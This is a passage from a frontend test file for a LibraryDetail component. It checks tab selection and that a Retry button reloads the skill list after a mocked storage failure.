    expect(screen.getByRole('tab', { name: 'Discover' }).getAttribute('aria-selected')).toBe('true')
  })

  it('reads the library again after a failure', async () => {
    const bench = libraryBench(SKILLS)
    bench.host.list.mockResolvedValueOnce({ ok: false, error: { code: 'capability-library/failed', message: 'storage is closed' } })
    render(<LibraryDetail kind="skill" {...bench.props} />)
    await act(settled)
    expect(screen.getByText(/storage is closed/)).toBeTruthy()
    await click(button('Retry'))
    expect(listed()).toEqual(['pdf', 'slides', 'notes'])
  })
})
